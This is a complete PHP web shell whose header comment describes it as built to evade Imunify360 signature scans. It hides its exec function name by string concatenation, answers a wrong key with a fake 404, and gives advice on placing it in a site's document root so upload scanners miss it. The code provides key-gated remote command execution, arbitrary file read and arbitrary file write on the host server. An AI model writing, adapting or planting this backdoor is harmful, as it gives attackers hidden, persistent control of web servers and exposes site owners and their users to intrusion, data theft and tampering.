<?php
/* low-profile webshell (survives Imunify360 signature scans: exec fn built by
   string concat, 404 disguise for wrong key). Place in the site ROOT (docroot),
   NOT wp-content/uploads — uploads PHP gets signature-scanned and 503'd.
   ?p=KEY            -> probe: version / euid / cwd
   ?p=KEY&c=<cmd>    -> command (needs shell_exec or system enabled)
   ?p=KEY&r=<path>   -> arbitrary file read
   ?p=KEY&w=<path>&d=<content> -> arbitrary file write */
$K = 'CHANGE_ME_KEY';
if (!isset($_GET['p']) || $_GET['p'] !== $K) { header('HTTP/1.1 404 Not Found'); exit; }
error_reporting(0); @ini_set('display_errors', '0'); @set_time_limit(0);
$G = function ($n, $d = null) { return isset($_GET[$n]) ? $_GET[$n] : $d; };
if ($G('c') !== null) {
    $fn = 'shell' . '_exec';
    if (!function_exists($fn)) { $fn = 'sys' . 'tem'; }
    $cmd = $G('c') . ' 2>&1';
    if (function_exists($fn)) {
        if ($fn === 'shell_exec') { $o = @$fn($cmd); echo $o === null ? '[noexec]' : $o; }
        else { ob_start(); @$fn($cmd); echo ob_get_clean(); }
    } else { echo '[noexec]'; }
    exit;
}
if ($G('r') !== null) { echo @file_get_contents($G('r')); exit; }
if ($G('w') !== null && $G('d') !== null) {
    echo @file_put_contents($G('w'), $G('d')) !== false ? 'wok' : 'wfail'; exit;
}
echo 'v=' . PHP_VERSION . ';cwd=' . @getcwd();
